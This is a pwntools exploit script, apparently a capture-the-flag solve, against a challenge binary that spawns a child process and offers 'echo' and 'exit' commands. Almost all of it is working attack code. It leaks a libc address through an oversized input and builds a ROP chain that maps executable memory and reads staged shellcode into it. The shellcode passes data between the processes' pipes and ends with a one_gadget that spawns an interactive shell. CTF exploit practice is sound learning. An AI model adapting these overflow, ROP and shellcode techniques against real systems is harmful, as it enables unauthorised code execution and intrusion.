from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)
_arch = 64

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    #read from 3, write to 6
    _sendline(b'[+] Child Spawned Successfully!', b'echo')
    _sendline(b'[+] Waiting Child', b'1' * 0xff)
    chall.recvuntil(b'1\n')
    _tls = int.from_bytes(chall.recv(6), 'little')
    libc.address = _tls + 0x39c0
    payload = b'1' * 0x118
    rop = ROP(libc)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
    pop_rdx = rop.find_gadget(['pop rdx', 'ret'])[0]
    pop_rcx = rop.find_gadget(['pop rcx', 'ret'])[0]
    pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]
    jmp_rax = libc.address + 0x2a147
    shl_r9_cl = libc.address + 0x54d69
    _base = 0x13370000
    payload += flat({0:
                     p(pop_rdi) + p(_tls - 0x910) +
                     p(pop_rcx) + p(0xff) +
                     p(shl_r9_cl) * 2 +
                     p(pop_rdi) + p(_base) +
                     p(pop_rsi) + p(0x4000) +
                     p(pop_rdx) + p(7) +
                     p(pop_rcx) + p(0x32) +
                     p(libc.sym['mmap']) +
                     p(pop_rdi) + p(3) +
                     p(pop_rsi) + p(_base) +
                     p(pop_rdx) + p(0x64) +
                     p(libc.sym['read']) +
                     p(pop_rax) + p(_base) +
                     p(jmp_rax)
                     })
    payload += b'1' * (0x910 - len(payload)) + p(_tls) * 3 + p(1) + p(0) + b'1' * 0x10
    _sendline(b'[+] Enter command (banner, getuid, pwd, echo, exit):', b'echo')
    _sendline(b'[+] Waiting Child', payload)
    payload = b''
    s = b'Child Exiting...\n'
    payload += asm(shellcraft.read(0, _base, 0x1000))
    _sendline(b'[+] Enter command (banner, getuid, pwd, echo, exit):', payload)
    payload += asm(f'''
                    mov rdi, {libc.address - 0x2898}
                    mov rdi, [rdi]
                    mov rsi, {_base + 0x600 + 0x108}
                    mov [rsi], rdi
                    ''')
    payload += asm(shellcraft.write(6, _base + 0x900, 4) + shellcraft.write(6, _base + 0x600, 0x300) + shellcraft.read(3, _base + 0x500, 0x64) + shellcraft.write(6, _base + 0x330, 4) + shellcraft.write(6, _base + 0x300, len(s)))
    payload += asm(f'''
                    mov rdi, 0
                    mov rax, {libc.sym['pthread_exit']}
                    call rax
                    ''')
    payload += b'\x90' * (0x2f0 - len(payload)) + p(0x300) + p(0x300)
    payload += s
    payload += b'\x90' * (0x330 - len(payload)) + p(len(s))
    payload += b'\x90' * (0x710 - len(payload))
    _one_gadget = libc.address + 0xebc88
    payload += p(libc.address - 0x1000) + p(pop_rsi) + p(0) + p(pop_rdx) + p(0) + p(_one_gadget)
    payload += b'\x90' * (0x900 - len(payload)) + p(0x300)
    context.log_level = 'debug'
    _sendline(b'[+] Waiting Child', payload)
    _sendline(b'[+] Enter command (banner, getuid, pwd, echo, exit):', b'exit')
    check()

if __name__ == "__main__":
    main()
